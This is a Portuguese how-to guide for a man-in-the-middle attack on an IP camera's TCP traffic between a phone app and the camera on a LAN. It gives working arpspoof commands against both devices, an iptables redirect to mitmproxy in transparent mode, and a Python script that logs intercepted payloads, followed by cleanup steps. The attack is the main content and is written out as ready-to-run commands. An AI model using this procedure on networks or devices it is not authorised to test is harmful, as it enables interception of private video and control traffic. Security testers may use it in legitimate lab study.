# Documentação: Interceptação Ativa (MITM) em Câmera IP via TCP

**Objetivo:** Estabelecer um ataque Man-in-the-Middle (MITM) para interceptar, analisar e manipular o tráfego de rede TCP proprietário entre um aplicativo móvel e uma câmera IP na rede local.

**Ambiente e Variáveis Alvo:**
* **IP da Câmera:** `192.168.0.101`
* **Porta Alvo:** `34567` (Tráfego de vídeo/gerenciamento)
* **IP do Celular (App):** `<ip_do_celular>` (Substituir pelo IP real)
* **Interface de Rede do Atacante:** `<sua_interface>` (ex: `eth0`, `wlan0`)

## Pré-requisitos
O ambiente Linux atacante deve ter os seguintes pacotes instalados:
* `dsniff` (fornece a ferramenta `arpspoof`)
* `iptables` (gerenciamento de regras de firewall)
* `mitmproxy` (proxy de interceptação)

---

## Passo 1: Habilitar o Roteamento de Pacotes (IP Forwarding)
Para atuar como um roteador invisível e não derrubar a conexão legítima entre o celular e a câmera, é necessário habilitar o encaminhamento de pacotes no kernel do Linux.

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

## Passo 2: Executar o ARP Spoofing (Man-in-the-Middle)
É necessário enganar simultaneamente ambos os dispositivos para que todo o tráfego passe pela máquina atacante. **Mantenha os dois comandos rodando em terminais separados.**

**Terminal 1 (Enganando a Câmera):**
Diz à câmera que o endereço MAC do atacante pertence ao IP do celular.
```bash
sudo arpspoof -i <sua_interface> -t 192.168.0.101 <ip_do_celular>
```

**Terminal 2 (Enganando o Celular):**
Diz ao celular que o endereço MAC do atacante pertence ao IP da câmera.
```bash
sudo arpspoof -i <sua_interface> -t <ip_do_celular> 192.168.0.101
```

## Passo 3: Redirecionamento de Tráfego com iptables
Como o aplicativo original não possui configurações de proxy, o tráfego direcionado à porta da câmera precisa ser capturado e redirecionado internamente para a porta de escuta do `mitmproxy` (padrão `8080`).

**Terminal 3:**
```bash
sudo iptables -t nat -A PREROUTING -p tcp --dport 34567 -j REDIRECT --to-port 8080
```

## Passo 4: Script de Manipulação TCP em Python
O `mitmproxy` foca nativamente em HTTP/HTTPS. Para dissecar os pacotes binários brutos da porta `34567`, utiliza-se um script em Python acoplado ao proxy.

Crie um arquivo chamado `analisa_camera.py` com o seguinte conteúdo:

```python
from mitmproxy import tcp

def tcp_message(flow: tcp.TCPFlow):
    """
    Função engatilhada sempre que uma nova mensagem TCP é interceptada.
    """
    # Isola a mensagem mais recente do fluxo
    message = flow.messages[-1]
    
    # Identifica o sentido do tráfego
    if message.from_client:
        direcao = "[App -> Câmera]"
    else:
        direcao = "[Câmera -> App]"
    
    # Extrai o payload bruto em formato hexadecimal
    payload_hex = message.content.hex()
    
    # Exibe no log (limitado a 100 caracteres para visualização limpa)
    print(f"{direcao} {len(message.content)} bytes | Hex: {payload_hex[:100]}...")
```

## Passo 5: Inicialização do MITMProxy
Execute o proxy em modo transparente, indicando que as conexões para o IP da câmera devem ser tratadas como TCP puro e carregando o script de análise.

**Terminal 4:**
```bash
mitmproxy --mode transparent --tcp-hosts 192.168.0.101 -s analisa_camera.py
```
* **Uso:** Abra o aplicativo da câmera no celular. O tráfego começará a aparecer na interface. Pressione `Shift + E` dentro do `mitmproxy` para abrir o *Event Log* e visualizar as saídas hexadecimais do script Python.

---

## Passo 6: Restauração do Ambiente (Limpeza)
Ao finalizar os testes e a coleta de dados, reverta as configurações para devolver a rede ao estado normal.

1.  Pare os processos do `arpspoof` e do `mitmproxy` com `Ctrl + C`.
2.  Remova a regra de redirecionamento do firewall:
    ```bash
    sudo iptables -t nat -D PREROUTING -p tcp --dport 34567 -j REDIRECT --to-port 8080
    ```
3.  Desabilite o roteamento de pacotes (opcional, ele desativa ao reiniciar a máquina):
    ```bash
    sudo sysctl -w net.ipv4.ip_forward=0
    ```